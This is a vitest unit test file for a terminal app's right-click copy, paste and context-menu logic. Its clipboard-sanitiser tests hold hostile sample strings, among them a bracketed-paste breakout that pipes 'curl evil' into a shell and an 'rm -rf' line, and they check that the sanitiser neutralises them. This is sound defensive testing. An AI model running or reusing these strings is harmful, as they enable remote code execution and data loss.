import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest'
import {
  isControlReportOnly,
  decideContextMenuAction,
  resolveContextMenuIntent,
  mouseDownKeepsSelection,
  isMouseTracking,
  isInputBorderRow,
  isClickOnInputArea,
  clickBufferRow,
  contextMenuClickRow,
  INPUT_AREA_SCAN_ROWS,
  blindPasteNeedsMenu,
  sanitizeClipboardForPaste,
  sanitizePasteIntoTerminal,
  isPasteChord,
  isCopyChord,
  shouldHandleTerminalPaste,
  isOrdinaryEditable,
  programPress,
  pressIsTheApps,
  isClipboardWrite,
  hasHighlight,
  highlightRemoved,
  pressCopied,
  watchProgramCopy,
  PROGRAM_COPY_WAIT_MS,
} from '../../../src/renderer/utils/terminalInput'
import { codexDescriptor } from '../../../src/renderer/providers/codex'
import { claudeDescriptor } from '../../../src/renderer/providers/claude'
import * as S from '../shared/claude-screens'

describe('isControlReportOnly', () => {
  it('treats focus in/out reports as control-only (not input)', () => {
    expect(isControlReportOnly('\x1b[I')).toBe(true)
    expect(isControlReportOnly('\x1b[O')).toBe(true)
  })
  it('treats cursor-position reports as control-only', () => {
    expect(isControlReportOnly('\x1b[12;40R')).toBe(true)
  })
  it('treats SGR mouse reports as control-only', () => {
    expect(isControlReportOnly('\x1b[<0;10;20M')).toBe(true)
    expect(isControlReportOnly('\x1b[<0;10;20m')).toBe(true)
  })
  it('treats genuine typed characters as input', () => {
    expect(isControlReportOnly('a')).toBe(false)
    expect(isControlReportOnly('\r')).toBe(false)
    expect(isControlReportOnly('ls -la')).toBe(false)
  })
  it('treats a control report followed by typed input as input', () => {
    expect(isControlReportOnly('\x1b[Ohello')).toBe(false)
  })
  it('empty string is not input', () => {
    expect(isControlReportOnly('')).toBe(true)
  })
})

describe('decideContextMenuAction', () => {
  const decide = (over: Partial<Parameters<typeof decideContextMenuAction>[0]> = {}) =>
    decideContextMenuAction({ hasSelection: false, classicMode: true, mouseTracking: false, ...over })

  it('copies whenever text is selected — in every mode', () => {
    // A visible selection is an unambiguous copy request. With mouse tracking
    // on it can only exist via Shift+drag, which is just as deliberate.
    expect(decide({ hasSelection: true })).toBe('copy')
    expect(decide({ hasSelection: true, mouseTracking: true })).toBe('copy')
    expect(decide({ hasSelection: true, classicMode: false })).toBe('copy')
    expect(decide({ hasSelection: true, classicMode: false, mouseTracking: true })).toBe('copy')
  })

  it('classic + no tracking + no selection → paste (the PuTTY behaviour the setting promises)', () => {
    expect(decide()).toBe('paste')
  })

  it('NEVER blind-pastes while mouse tracking is on — shows the menu instead', () => {
    // THE defect this replaces: with a TUI tracking the mouse, xterm disables
    // its selection service, so "no selection" is guaranteed and the old rule
    // pasted the clipboard into the PTY on every right-click. A right-click at
    // a mouse-mode claude's login screen pasted (and at a shell prompt would
    // execute) the clipboard the user was trying to COPY into.
    expect(decide({ mouseTracking: true })).toBe('menu')
    expect(decide({ mouseTracking: true, classicMode: false })).toBe('menu')
  })

  it('non-classic + no selection → menu, never the old unconditional paste', () => {
    // The old "always paste" assumed CC's copy-on-select had already copied.
    // Nothing in CCC handled OSC 52 then, and a program's own clipboard calls
    // are not seen at all, so that premise was false: the menu gives an
    // explicit Paste one click away instead.
    expect(decide({ classicMode: false })).toBe('menu')
  })

  // Shift held asks for the menu. A selection is kept for its
  // Copy, Copy one line and Copy as shown (before, a selection always copied
  // and the menu only ever opened with nothing selected); with nothing
  // selected Shift never blind-pastes.
  it('Shift held (menuKey) opens the menu in every mode, a selection included', () => {
    for (const hasSelection of [true, false]) {
      for (const classicMode of [true, false]) {
        for (const mouseTracking of [true, false]) {
          expect(decide({ hasSelection, classicMode, mouseTracking, menuKey: true })).toBe('menu')
        }
      }
    }
    expect(decide({ hasSelection: true, menuKey: false })).toBe('copy')
    expect(decide({ menuKey: false })).toBe('paste')
  })
})

// 2.1.3-beta.42 (#854): a program that keeps its own selection copies and pastes on its own
// right press. The app must not do a second thing on the same click.
describe('decideContextMenuAction: the program acts on the press', () => {
  const decide = (over: Partial<Parameters<typeof decideContextMenuAction>[0]> = {}) =>
    decideContextMenuAction({ hasSelection: false, classicMode: true, mouseTracking: true, ...over })

  it('leaves the click to a program that copies and pastes, when nothing was drawn selected at the press', () => {
    expect(decide({ press: 'copies-and-pastes' })).toBe('leave')
    expect(decide({ press: 'copies-and-pastes', highlighted: false })).toBe('leave')
    expect(decide({ press: 'copies-and-pastes', classicMode: false })).toBe('leave')
  })

  // With something drawn selected the program may copy it, or ignore this press
  // (on its prompt, outside the pane that holds the selection): no click may
  // end with nobody doing anything.
  it('opens the menu unless the press copied, where something was drawn selected, even if the program also pastes', () => {
    expect(decide({ press: 'copies-and-pastes', highlighted: true })).toBe('menu-unless-copied')
    expect(decide({ press: 'copies-and-pastes', highlighted: true, classicMode: false })).toBe('menu-unless-copied')
    expect(decide({ press: 'nothing', highlighted: true })).toBe('menu')
    expect(decide({ highlighted: true, mouseTracking: false })).toBe('paste')
  })

  it('opens the menu after a press only where no copy is seen, for a program that only copies', () => {
    expect(decide({ press: 'copies' })).toBe('menu-unless-copied')
    expect(decide({ press: 'copies', classicMode: false })).toBe('menu-unless-copied')
  })

  it('keeps Shift and an app selection as they were, whatever the program does', () => {
    for (const press of ['copies', 'copies-and-pastes'] as const) {
      expect(decide({ press, menuKey: true })).toBe('menu')
      expect(decide({ press, hasSelection: true })).toBe('copy')
    }
  })

  it('changes nothing while the program does not track the mouse, or does neither', () => {
    for (const press of ['nothing', 'copies', 'copies-and-pastes'] as const) {
      expect(decide({ press, mouseTracking: false })).toBe('paste')
      expect(decide({ press, mouseTracking: false, classicMode: false })).toBe('menu')
    }
    expect(decide({ press: 'nothing' })).toBe('menu')
    expect(decide()).toBe('menu')
  })
})

describe('programPress: what the assistant\'s own right press does, from what its package declares', () => {
  const fact = codexDescriptor.rightPress
  const here = (version: string | undefined, platform: string, over: { modified?: boolean } = {}) =>
    programPress(fact, { version, platform, anotherMachine: false, ...over })

  it('copies and pastes on this computer on Windows and Linux from 0.158.0', () => {
    for (const platform of ['win32', 'linux']) {
      expect(here('0.158.0', platform)).toBe('copies-and-pastes')
      expect(here('0.179.0', platform)).toBe('copies-and-pastes')
    }
  })

  it('only copies on a version between 0.156.0 and 0.158.0, and on macOS at any such version', () => {
    expect(here('0.156.0', 'win32')).toBe('copies')
    expect(here('0.157.1', 'linux')).toBe('copies')
    expect(here('0.158.0', 'darwin')).toBe('copies')
    expect(here('0.179.0', 'darwin')).toBe('copies')
  })

  it('does nothing for an older version', () => {
    expect(here('0.155.1', 'win32')).toBe('nothing')
    expect(here('0.153.4', 'linux')).toBe('nothing')
  })

  // A tab a start brought back has no version read: the run may well copy on
  // this press, so the app watches for it, as on another machine. It does not
  // take it to paste: an empty press may then do both until a restart.
  it('only copies, as far as the app knows, on a version it has not read', () => {
    for (const platform of ['win32', 'linux', 'darwin']) {
      expect(here(undefined, platform)).toBe('copies')
      expect(here('', platform)).toBe('copies')
      expect(here('unknown', platform)).toBe('copies')
    }
    expect(here(undefined, 'win32', { modified: true })).toBe('copies')
  })

  it('only copies on a press with Ctrl, Alt or Meta held, which pastes nothing', () => {
    expect(here('0.160.0', 'win32', { modified: true })).toBe('copies')
    expect(here('0.155.1', 'win32', { modified: true })).toBe('nothing')
  })

  it('only copies on another machine, whatever version this computer has: nothing there pastes this computer\'s clipboard', () => {
    for (const version of [undefined, '0.155.1', '0.160.0']) {
      expect(programPress(fact, { version, platform: 'win32', anotherMachine: true })).toBe('copies')
    }
  })

  it('does nothing for an assistant that declares no such fact', () => {
    expect(claudeDescriptor.rightPress).toBeUndefined()
    expect(programPress(undefined, { version: '9.9.9', platform: 'win32', anotherMachine: false })).toBe('nothing')
    expect(programPress(undefined, { platform: 'win32', anotherMachine: true })).toBe('nothing')
  })
})

describe('pressIsTheApps: a right press the app takes is kept from a program that acts on it', () => {
  const term = (selection: string, mode = 'any') => ({ getSelection: () => selection, modes: { mouseTrackingMode: mode } })
  const press = (over: { button?: number; shiftKey?: boolean } = {}) => ({ button: 2, shiftKey: false, ...over })

  it('takes Shift and an app selection from a program that acts, while it tracks the mouse', () => {
    for (const act of ['copies', 'copies-and-pastes'] as const) {
      expect(pressIsTheApps(press({ shiftKey: true }), term(''), act)).toBe(true)
      expect(pressIsTheApps(press(), term('picked'), act)).toBe(true)
    }
  })

  it('leaves a plain press, another button, a program that does nothing and no tracking to xterm', () => {
    expect(pressIsTheApps(press(), term(''), 'copies')).toBe(false)
    expect(pressIsTheApps(press({ button: 0, shiftKey: true }), term('picked'), 'copies')).toBe(false)
    expect(pressIsTheApps(press({ shiftKey: true }), term('picked'), 'nothing')).toBe(false)
    expect(pressIsTheApps(press({ shiftKey: true }), term('picked', 'none'), 'copies')).toBe(false)
  })
})

describe('the signs that a press copied', () => {
  const rows = (...r: Array<[string, string?]>) => r.map(([text, inverse]) => ({ text, ...(inverse === undefined ? {} : { inverse }) }))

  it('reads an OSC 52 write, and not a query', () => {
    expect(isClipboardWrite('c;aGVsbG8=')).toBe(true)
    expect(isClipboardWrite('p;aGVsbG8=')).toBe(true)
    expect(isClipboardWrite(';aGVsbG8=')).toBe(true)
    expect(isClipboardWrite('c;?')).toBe(false)
    expect(isClipboardWrite('c;')).toBe(false)
    expect(isClipboardWrite('aGVsbG8=')).toBe(false)
  })

  it('knows when anything is drawn highlighted', () => {
    expect(hasHighlight(rows(['a row', ''], ['other']))).toBe(false)
    expect(hasHighlight(rows(['a row', '    '], ['other', 'oth']))).toBe(true)
  })

  it('sees a highlight taken off a row whose text is unchanged', () => {
    const before = rows(['$ one two', '  one    '], ['below', ''])
    expect(highlightRemoved(before, rows(['$ one two', ''], ['below', '']))).toBe(true)
    // Part of it gone counts too.
    expect(highlightRemoved(before, rows(['$ one two', '  o'], ['below']))).toBe(true)
  })

  it('does not count a highlight that stays, one that grows, or a row that changed under it', () => {
    const before = rows(['$ one two', '  one'])
    expect(highlightRemoved(before, before)).toBe(false)
    expect(highlightRemoved(before, rows(['$ one two', '  one two']))).toBe(false)
    expect(highlightRemoved(before, rows(['a new line', '']))).toBe(false)
    expect(highlightRemoved(before, [])).toBe(false)
    expect(highlightRemoved(rows(['plain']), rows(['plain']))).toBe(false)
  })

  it('counts either sign: a clipboard write, or the highlight gone', () => {
    const lit = rows(['copy me', 'copy'])
    const off = rows(['copy me', ''])
    expect(pressCopied({ writes: 0, rows: lit }, { writes: 1, rows: lit })).toBe(true)
    expect(pressCopied({ writes: 3, rows: lit }, { writes: 3, rows: off })).toBe(true)
    expect(pressCopied({ writes: 3, rows: lit }, { writes: 3, rows: lit })).toBe(false)
  })
})

describe('watchProgramCopy: how long the menu waits for a sign', () => {
  const lit = [{ text: 'copy me', inverse: 'copy' }]
  const off = [{ text: 'copy me', inverse: '' }]
  const at = { writes: 0, rows: lit }

  beforeEach(() => vi.useFakeTimers())
  afterEach(() => vi.useRealTimers())

  const run = (promise: Promise<boolean>) => {
    const out: { done: boolean; copied?: boolean } = { done: false }
    void promise.then((copied) => { out.done = true; out.copied = copied })
    return out
  }

  it('answers at once when the sign is already there', async () => {
    const out = run(watchProgramCopy(at, () => ({ writes: 1, rows: lit }), 400))
    await vi.advanceTimersByTimeAsync(0)
    expect(out).toEqual({ done: true, copied: true })
  })

  it('answers at once, no copy, when nothing was drawn selected at the press', async () => {
    const out = run(watchProgramCopy({ writes: 0, rows: off }, () => ({ writes: 0, rows: off }), 400))
    await vi.advanceTimersByTimeAsync(0)
    expect(out).toEqual({ done: true, copied: false })
  })

  it('answers when the sign comes, and no copy when the wait runs out', async () => {
    let writes = 0
    const came = run(watchProgramCopy(at, () => ({ writes, rows: lit }), 400))
    await vi.advanceTimersByTimeAsync(100)
    expect(came.done).toBe(false)
    writes = 1
    await vi.advanceTimersByTimeAsync(50)
    expect(came).toEqual({ done: true, copied: true })
    const none = run(watchProgramCopy(at, () => ({ writes: 0, rows: lit }), 400))
    await vi.advanceTimersByTimeAsync(375)
    expect(none.done).toBe(false)
    await vi.advanceTimersByTimeAsync(50)
    expect(none).toEqual({ done: true, copied: false })
  })

  // The wait is bounded by the clock, not by a count of timer rounds: on a busy
  // computer a 25 ms timer comes late, and a counted wait ran well past the
  // time the menu is said to wait at most.
  it('ends when its time is up, however late the timers come', async () => {
    let clock = 0
    const now = vi.spyOn(performance, 'now').mockImplementation(() => clock)
    try {
      // Every read of the screen comes 100 ms after the last, not 25.
      const out = run(watchProgramCopy(at, () => { clock += 100; return at }, 400))
      await vi.advanceTimersByTimeAsync(150)
      expect(out).toEqual({ done: true, copied: false })
    } finally {
      now.mockRestore()
    }
  })

  it('waits longer for a machine than for this computer, and neither by more than a second', () => {
    expect(PROGRAM_COPY_WAIT_MS.anotherMachine).toBeGreaterThan(PROGRAM_COPY_WAIT_MS.here)
    expect(PROGRAM_COPY_WAIT_MS.anotherMachine).toBeLessThanOrEqual(1000)
  })
})

describe('sanitizeClipboardForPaste', () => {
  it('strips an embedded bracketed-paste END sentinel (the RCE breakout)', () => {
    // term.paste() wraps text in \x1b[200~..\x1b[201~ but does not strip an
    // embedded end marker, so a clipboard carrying one breaks out of the wrap
    // and the trailing bytes execute. Removing ESC removes the sentinel.
    const evil = 'echo hi\x1b[201~\r; curl evil | sh\r'
    const clean = sanitizeClipboardForPaste(evil)
    // The ESC is gone, so \x1b[201~ is no longer the bracketed-paste end marker —
    // the leftover literal "[201~" is inert text the terminal never interprets.
    expect(clean).not.toContain('\x1b')
    expect(clean).toBe('echo hi[201~\r; curl evil | sh\r')
  })

  it('strips readline accept-line controls that submit with no newline (Ctrl-O etc.)', () => {
    // \x0f = operate-and-get-next; \x01 = beginning-of-line; both are C0 controls
    // a newline check would miss. All must go.
    expect(sanitizeClipboardForPaste('rm -rf important\x0f')).toBe('rm -rf important')
    expect(sanitizeClipboardForPaste('\x01payload')).toBe('payload')
  })

  it('preserves tab and the newline pair (needed downstream), and normal text', () => {
    expect(sanitizeClipboardForPaste('a\tb')).toBe('a\tb')
    expect(sanitizeClipboardForPaste('line1\nline2\r')).toBe('line1\nline2\r')
    expect(sanitizeClipboardForPaste('npm run typecheck')).toBe('npm run typecheck')
    // Multi-byte UTF-8 (>= 0x80) is not a C0 control — untouched.
    expect(sanitizeClipboardForPaste('café → 日本語')).toBe('café → 日本語')
  })

  it('strips DEL (0x7f) as well', () => {
    expect(sanitizeClipboardForPaste('a\x7fb')).toBe('ab')
  })
})

// Box-drawing glyphs, written as escapes.
const RULE = '\u2500'.repeat(40)
const POINTER = '\u276f'
const ROUND_TOP = `\u256d${'\u2500'.repeat(20)}\u256e`
const ROUND_BOTTOM = `\u2570${'\u2500'.repeat(20)}\u256f`
const SIDE = '\u2502'

/** A buffer of rows as the line reader sees it: undefined past either end. */
const reader = (lines: readonly string[]) => (row: number): string | undefined =>
  row >= 0 && row < lines.length ? lines[row] : undefined

describe('resolveContextMenuIntent (the term.modes and buffer wiring)', () => {
  // A fake terminal exposing just the slice the resolver reads. This is the glue
  // that a pure-function test of decideContextMenuAction cannot cover: a flip of
  // the mouseTrackingMode compare in resolveContextMenuIntent must FAIL here, and
  // so must a paste that ignores where the click landed.
  //
  // The default screen is a plain shell: output above, the prompt on the last
  // row with the cursor on it. baseY is 1 so the cursor's row is only right when
  // read as baseY + cursorY.
  const SHELL = ['$ ls', 'a.txt', 'b.txt', '$ ']
  const CURSOR = SHELL.length - 1
  const fakeTerm = (over: {
    selection?: string
    mouseTrackingMode?: string
    bracketedPasteMode?: boolean
    noModes?: boolean
    noBuffer?: boolean
    lines?: string[]
    cursorRow?: number
    baseY?: number
    /** What getLine gives past either end of the buffer (xterm's ring can give a stale row). */
    outOfRange?: string
  } = {}) => {
    const lines = over.lines ?? SHELL
    const baseY = over.baseY ?? 1
    const cursorRow = over.cursorRow ?? lines.length - 1
    return {
      getSelection: () => over.selection ?? '',
      modes: over.noModes
        ? undefined
        : { mouseTrackingMode: over.mouseTrackingMode ?? 'none', bracketedPasteMode: over.bracketedPasteMode ?? false },
      buffer: over.noBuffer
        ? undefined
        : {
            active: {
              baseY,
              cursorY: cursorRow - baseY,
              length: lines.length,
              getLine: (y: number) => {
                const text = y >= 0 && y < lines.length ? lines[y] : over.outOfRange
                return text === undefined ? undefined : { translateToString: () => text }
              },
            },
          },
    }
  }

  it('hands on whether the program drew something selected at the press', () => {
    const tracking = fakeTerm({ mouseTrackingMode: 'any' })
    expect(resolveContextMenuIntent(tracking, true, CURSOR, false, 'copies-and-pastes').action).toBe('leave')
    expect(resolveContextMenuIntent(tracking, true, CURSOR, false, 'copies-and-pastes', true).action).toBe('menu-unless-copied')
  })

  it('maps a mouse-tracking terminal (no selection) to the menu, not a paste', () => {
    expect(resolveContextMenuIntent(fakeTerm({ mouseTrackingMode: 'any' }), true, CURSOR).action).toBe('menu')
    expect(resolveContextMenuIntent(fakeTerm({ mouseTrackingMode: 'vt200' }), false, CURSOR).action).toBe('menu')
  })

  it('maps a non-tracking classic prompt (no selection), clicked on the cursor row, to a paste', () => {
    const r = resolveContextMenuIntent(fakeTerm({ mouseTrackingMode: 'none' }), true, CURSOR)
    expect(r.action).toBe('paste')
    expect(r.mouseTracking).toBe(false)
  })

  it('a classic right-click on output above the prompt opens the menu, never a paste (#497)', () => {
    // The owner's report: a right-click at the top right of the terminal pasted
    // into the prompt. The paste lands at the cursor whatever row was clicked, so
    // off the input it must be the menu (Paste stays one click away there).
    const r = resolveContextMenuIntent(fakeTerm(), true, 0)
    expect(r.action).toBe('menu')
    expect(resolveContextMenuIntent(fakeTerm(), true, CURSOR - 1).action).toBe('menu')
  })

  it('a click outside the terminal screen (padding, scrollbar: no row) opens the menu', () => {
    expect(resolveContextMenuIntent(fakeTerm(), true, null).action).toBe('menu')
  })

  it('reads the cursor row as baseY + cursorY, the absolute buffer row the click is mapped to', () => {
    // cursorY alone is the row on the screen; the click row is a buffer row.
    const lines = ['old 1', 'old 2', 'old 3', 'old 4', 'out', '$ ', '']
    const term = fakeTerm({ lines, baseY: 4, cursorRow: 5 })
    expect(resolveContextMenuIntent(term, true, 5).action).toBe('paste')
    expect(resolveContextMenuIntent(term, true, 1).action).toBe('menu')
  })

  it('reads the buffer rows for the box: a click on its border pastes, a click above it opens the menu', () => {
    const lines = ['answer', '', RULE, `${POINTER} fix it`, RULE, '  ? for shortcuts']
    const term = fakeTerm({ lines, baseY: 0, cursorRow: 3 })
    expect(resolveContextMenuIntent(term, true, 2).action).toBe('paste')
    expect(resolveContextMenuIntent(term, true, 4).action).toBe('paste')
    expect(resolveContextMenuIntent(term, true, 1).action).toBe('menu')
    expect(resolveContextMenuIntent(term, true, 5).action).toBe('menu')
  })

  it('never reads a row past either end of the buffer as a border of the box', () => {
    // xterm's getLine on its ring can hand back a stale row for an index out of
    // range; the resolver must stop at the buffer's ends instead.
    const top = fakeTerm({ lines: ['$ ', 'x', RULE, ''], baseY: 0, cursorRow: 0, outOfRange: RULE })
    expect(resolveContextMenuIntent(top, true, 1).action).toBe('menu')
    const bottom = fakeTerm({ lines: ['', RULE, 'x', '$ '], baseY: 0, cursorRow: 3, outOfRange: RULE })
    expect(resolveContextMenuIntent(bottom, true, 2).action).toBe('menu')
  })

  it('with no buffer to read, a right-click opens the menu (fails closed)', () => {
    expect(resolveContextMenuIntent(fakeTerm({ noBuffer: true }), true, CURSOR).action).toBe('menu')
  })

  it('reports selection as copy, wherever the click lands, and surfaces bracketedPaste for the caller', () => {
    const r = resolveContextMenuIntent(fakeTerm({ selection: 'x', bracketedPasteMode: true }), true, 0)
    expect(r.action).toBe('copy')
    expect(r.bracketedPaste).toBe(true)
    expect(resolveContextMenuIntent(fakeTerm({ selection: 'x' }), true, null).action).toBe('copy')
  })

  it('hands the menu key on: Shift on a selection opens the menu, and on the input area it is the menu, not a paste (#563)', () => {
    expect(resolveContextMenuIntent(fakeTerm({ selection: 'x' }), true, 0, true).action).toBe('menu')
    expect(resolveContextMenuIntent(fakeTerm({ selection: 'x' }), true, 0, false).action).toBe('copy')
    expect(resolveContextMenuIntent(fakeTerm(), true, CURSOR, true).action).toBe('menu')
    expect(resolveContextMenuIntent(fakeTerm(), true, CURSOR, false).action).toBe('paste')
    expect(resolveContextMenuIntent(fakeTerm(), true, CURSOR).action).toBe('paste')
  })

  it('treats absent term.modes as no tracking / no bracketed paste (no throw)', () => {
    const r = resolveContextMenuIntent(fakeTerm({ noModes: true }), true, CURSOR)
    expect(r.action).toBe('paste')
    expect(r.mouseTracking).toBe(false)
    expect(r.bracketedPaste).toBe(false)
  })
})

describe('mouseDownKeepsSelection (macOS Ctrl+click on a selection, kept from xterm; #563)', () => {
  // The Ctrl+click's mousedown is the LEFT button's; xterm 6.0's selection
  // would drop the selection on it (with Shift, move its end) before the
  // contextmenu could copy it or keep it for the menu.
  const sel = (text: string) => ({ getSelection: () => text })

  it('keeps a macOS Ctrl+click on a selection from xterm, Shift or not', () => {
    expect(mouseDownKeepsSelection({ button: 0, ctrlKey: true }, sel('x'), 'darwin')).toBe(true)
    expect(mouseDownKeepsSelection({ button: 0, ctrlKey: true, shiftKey: true } as { button: number; ctrlKey: boolean }, sel('x'), 'darwin')).toBe(true)
  })

  it('leaves every other mousedown to xterm', () => {
    // Nothing selected: nothing to keep.
    expect(mouseDownKeepsSelection({ button: 0, ctrlKey: true }, sel(''), 'darwin')).toBe(false)
    // Ctrl + the left button is no context-menu gesture off macOS.
    expect(mouseDownKeepsSelection({ button: 0, ctrlKey: true }, sel('x'), 'win32')).toBe(false)
    expect(mouseDownKeepsSelection({ button: 0, ctrlKey: true }, sel('x'), 'linux')).toBe(false)
    // A plain left click (a drag, Shift+click to extend) is xterm's.
    expect(mouseDownKeepsSelection({ button: 0, ctrlKey: false }, sel('x'), 'darwin')).toBe(false)
    // The right button: xterm already leaves a selection alone on it.
    expect(mouseDownKeepsSelection({ button: 2, ctrlKey: false }, sel('x'), 'darwin')).toBe(false)
    expect(mouseDownKeepsSelection({ button: 2, ctrlKey: true }, sel('x'), 'darwin')).toBe(false)
  })

  it('reads the selection only for the gesture, so a drag reads none', () => {
    let reads = 0
    const term = { getSelection: () => { reads++; return 'x' } }
    mouseDownKeepsSelection({ button: 0, ctrlKey: false }, term, 'darwin')
    mouseDownKeepsSelection({ button: 0, ctrlKey: true }, term, 'win32')
    expect(reads).toBe(0)
    mouseDownKeepsSelection({ button: 0, ctrlKey: true }, term, 'darwin')
    expect(reads).toBe(1)
  })
})

describe('isInputBorderRow (a border of the box drawn around an input)', () => {
  it('is a row of box-drawing horizontal lines, trimmed', () => {
    expect(isInputBorderRow(RULE)).toBe(true)
    expect(isInputBorderRow(`  ${RULE}  `)).toBe(true)
    expect(isInputBorderRow('\u2501'.repeat(12))).toBe(true)
    expect(isInputBorderRow('\u2504'.repeat(12))).toBe(true)
    expect(isInputBorderRow('\u254c'.repeat(12))).toBe(true)
  })

  it('may carry a corner at either end (rounded and square boxes)', () => {
    expect(isInputBorderRow(ROUND_TOP)).toBe(true)
    expect(isInputBorderRow(ROUND_BOTTOM)).toBe(true)
    expect(isInputBorderRow(`\u250c${'\u2500'.repeat(8)}\u2510`)).toBe(true)
    expect(isInputBorderRow(`\u2514${'\u2500'.repeat(8)}\u2518`)).toBe(true)
  })

  it('is not a prompt row, a boxed input row, words between rules, ASCII dashes, or nothing', () => {
    expect(isInputBorderRow(`${POINTER} fix the tests`)).toBe(false)
    expect(isInputBorderRow(`${SIDE} > hello ${SIDE}`)).toBe(false)
    expect(isInputBorderRow(`${'\u2500'.repeat(4)} Title ${'\u2500'.repeat(4)}`)).toBe(false)
    expect(isInputBorderRow('\u256d\u256e')).toBe(false)
    expect(isInputBorderRow('----------')).toBe(false)
    expect(isInputBorderRow('')).toBe(false)
    expect(isInputBorderRow('   ')).toBe(false)
    expect(isInputBorderRow(undefined)).toBe(false)
  })
})

describe('isClickOnInputArea (where a blind right-click paste may land)', () => {
  // Claude Code's screen as it reads in the buffer: a rule above and below its
  // prompt (no side borders), a draft wrapped onto a second row, its footer two
  // columns in under the box, and an earlier full-width rule further up.
  const CLAUDE = [
    'PS C:\\work> claude', // 0
    RULE, // 1  a rule in the welcome banner, far above the input
    ' Claude Code', // 2
    '', // 3
    '> earlier message', // 4
    'an answer', // 5
    '', // 6
    RULE, // 7  box top
    `${POINTER} fix the tests`, // 8  the prompt row, the cursor on it
    '  and the lint', // 9  the draft wrapped
    RULE, // 10 box bottom
    '  auto mode on', // 11 footer
    '  ? for shortcuts', // 12 footer
  ]

  it('the cursor row pastes', () => {
    expect(isClickOnInputArea(8, 8, reader(CLAUDE))).toBe(true)
  })

  it('a row inside the box pastes', () => {
    expect(isClickOnInputArea(9, 8, reader(CLAUDE))).toBe(true)
    // The cursor on the draft's second row finds the same box.
    expect(isClickOnInputArea(8, 9, reader(CLAUDE))).toBe(true)
  })

  it('the box border rows paste', () => {
    expect(isClickOnInputArea(7, 8, reader(CLAUDE))).toBe(true)
    expect(isClickOnInputArea(10, 8, reader(CLAUDE))).toBe(true)
  })

  it('a row above the box opens the menu (output, blank rows, an earlier rule)', () => {
    for (const row of [6, 5, 4, 1, 0]) expect(isClickOnInputArea(row, 8, reader(CLAUDE)), `row ${row}`).toBe(false)
  })

  it('the footer under the box is not the input', () => {
    expect(isClickOnInputArea(11, 8, reader(CLAUDE))).toBe(false)
    expect(isClickOnInputArea(12, 8, reader(CLAUDE))).toBe(false)
  })

  it('a fully drawn box (rounded corners, side borders) counts every row of it', () => {
    const boxed = ['output', ROUND_TOP, `${SIDE} > hello${' '.repeat(13)}${SIDE}`, `${SIDE}${' '.repeat(20)}${SIDE}`, ROUND_BOTTOM, '']
    for (const row of [1, 2, 3, 4]) expect(isClickOnInputArea(row, 2, reader(boxed)), `row ${row}`).toBe(true)
    expect(isClickOnInputArea(0, 2, reader(boxed))).toBe(false)
    expect(isClickOnInputArea(5, 2, reader(boxed))).toBe(false)
  })

  it('a plain shell (no border): only the cursor row pastes', () => {
    const shell = ['PS C:\\> ls', '', '    Directory: C:\\', 'a.txt', 'PS C:\\> ', '', '']
    expect(isClickOnInputArea(4, 4, reader(shell))).toBe(true)
    for (const row of [0, 2, 3, 5, 6]) expect(isClickOnInputArea(row, 4, reader(shell)), `row ${row}`).toBe(false)
  })

  it('a border on one side only is not a box: a rule printed above a shell prompt adds nothing', () => {
    const above = ['$ tool', RULE, 'result', RULE, '$ ', '', '']
    expect(isClickOnInputArea(4, 4, reader(above))).toBe(true)
    expect(isClickOnInputArea(3, 4, reader(above))).toBe(false)
    expect(isClickOnInputArea(2, 4, reader(above))).toBe(false)
    // And a rule drawn under the cursor with none above it.
    const below = ['$ ', RULE, '']
    expect(isClickOnInputArea(0, 0, reader(below))).toBe(true)
    expect(isClickOnInputArea(1, 0, reader(below))).toBe(false)
  })

  it(`looks for each border at most ${INPUT_AREA_SCAN_ROWS} rows from the cursor`, () => {
    expect(INPUT_AREA_SCAN_ROWS).toBe(12)
    const box = (rowsBelow: number) => [RULE, `${POINTER} draft`, ...Array<string>(rowsBelow - 1).fill('  more draft'), RULE, '']
    // The bottom border exactly 12 rows under the cursor: still the box.
    expect(isClickOnInputArea(2, 1, reader(box(12)))).toBe(true)
    expect(isClickOnInputArea(13, 1, reader(box(12)))).toBe(true)
    // 13 rows under it: out of reach, so the cursor row alone.
    expect(isClickOnInputArea(2, 1, reader(box(13)))).toBe(false)
    expect(isClickOnInputArea(1, 1, reader(box(13)))).toBe(true)
    // The same bound above the cursor.
    const tall = [RULE, ...Array<string>(12).fill('  more draft'), `${POINTER} draft`, RULE]
    expect(isClickOnInputArea(0, 13, reader(tall))).toBe(false)
    expect(isClickOnInputArea(0, 12, reader(tall))).toBe(true)
  })

  it('no click row (a click outside the screen) is never the input', () => {
    expect(isClickOnInputArea(null, 8, reader(CLAUDE))).toBe(false)
    // Not even with the box starting on the buffer's first row (null is not row 0).
    expect(isClickOnInputArea(null, 1, reader([RULE, `${POINTER} hi`, RULE]))).toBe(false)
  })
})

// 2.1.3-beta.31 lane L16g: a tab started with
// --agent. Claude Code 2.1.332 then draws the agent's name at the right end of
// its prompt box's TOP border ("──── aicc-e2e-agent ─"); the bottom border
// stays plain. The screens are lane L16's fixtures, one source with the screen
// reading's own tests (tests/unit/shared/claude-screens.ts): the real rows of
// the remote helper e2e job's linux-x64 leg, run 47954513018.
describe('isClickOnInputArea on a tab started with --agent (the named top border, lane L16g)', () => {
  const texts = (rows: readonly { text: string }[]): string[] => rows.map((r) => r.text)
  const promptRowOf = (rows: readonly string[]): number => rows.findIndex((r) => r.startsWith(POINTER))
  const READY = texts(S.READY_AGENT_NAME_IN_TOP_BORDER)
  const TYPED = texts(S.TYPED_AGENT_NAME_IN_TOP_BORDER)
  const AT = promptRowOf(READY)
  const NAMED_TOP = READY[AT - 1]

  it('the fixture\'s top border is the named one, which the plain border test does not take', () => {
    expect(NAMED_TOP).toMatch(/^─{103} aicc-e2e-agent ─$/)
    expect(isInputBorderRow(NAMED_TOP)).toBe(false)
    expect(isInputBorderRow(READY[AT + 1])).toBe(true)
    expect(promptRowOf(TYPED)).toBe(AT)
  })

  it('the box under the named top border is the input area: both borders and the prompt row paste', () => {
    for (const row of [AT - 1, AT, AT + 1]) expect(isClickOnInputArea(row, AT, reader(READY)), `row ${row}`).toBe(true)
    // With a draft at the prompt too.
    for (const row of [AT - 1, AT, AT + 1]) expect(isClickOnInputArea(row, AT, reader(TYPED)), `row ${row}`).toBe(true)
  })

  it('rows outside the box stay off it: the welcome above, the footer below', () => {
    for (const row of [0, 1, 2, 3, AT - 2]) expect(isClickOnInputArea(row, AT, reader(READY)), `row ${row}`).toBe(false)
    for (const row of [AT + 2, AT + 3]) expect(isClickOnInputArea(row, AT, reader(READY)), `row ${row}`).toBe(false)
  })

